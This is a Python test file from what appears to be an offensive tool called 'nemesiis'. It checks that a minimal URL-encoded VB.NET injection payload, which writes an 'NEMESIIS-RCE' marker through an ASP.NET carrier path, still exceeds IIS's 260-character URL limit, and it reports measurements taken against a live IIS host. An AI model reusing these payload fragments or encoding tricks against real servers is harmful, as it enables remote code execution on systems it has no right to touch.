"""The request path cannot fit a stock 260-char URL limit -- measured, not assumed.

Measured 2026-12-10 against a live IIS/8.5 host: 250-char path -> 404, 260 -> 400.
Our shortest request is ~597 chars; the most aggressive minimisation we could build
(no MachineName, no marker split, no #If guard) is 418.

The cost driver is percent-encoding: a ~100-char VB program expands to ~312 chars in
the URL because spaces, quotes and the U+2028 separator all encode to 3+ characters.

This test pins the finding. If someone later shortens the delivery enough to fit, this
fails -- and that is the signal to update the claim rather than quietly leave a stale
"impossible" in the docs.
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from nemesiis import engine

CARRIER = ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15788.0_none_a5dd23fe06c504ac")
MINIMAL = [  # most aggressive form that still compiles and writes a marker
    ":%E2%80%9D,1)", "End%20Sub", "Shared%20Sub%20New",
    "Dim%20r=HttpContext.Current.Response",
    "r.Write(%E2%80%9CNEMESIIS-RCE:%E2%80%9D)",
    "End%20Sub", "Sub%20R(__ctrl)", "'nv",
]


def _len(body, dots=4):
    return len(engine.path_universal(CARRIER, body, "UniqXy", dots=dots))


def test_minimal_request_still_exceeds_the_stock_url_limit():
    n = _len(MINIMAL)
    assert n > 260, (
        "the minimal request now fits 260 chars (%d) -- if delivery really was "
        "shortened, update CHANGELOG/carriers docs rather than leaving the claim "
        "stale" % n)


def test_current_payload_is_larger_than_the_minimum():
    assert _len(engine.build_body("deadbeef")) > _len(MINIMAL)
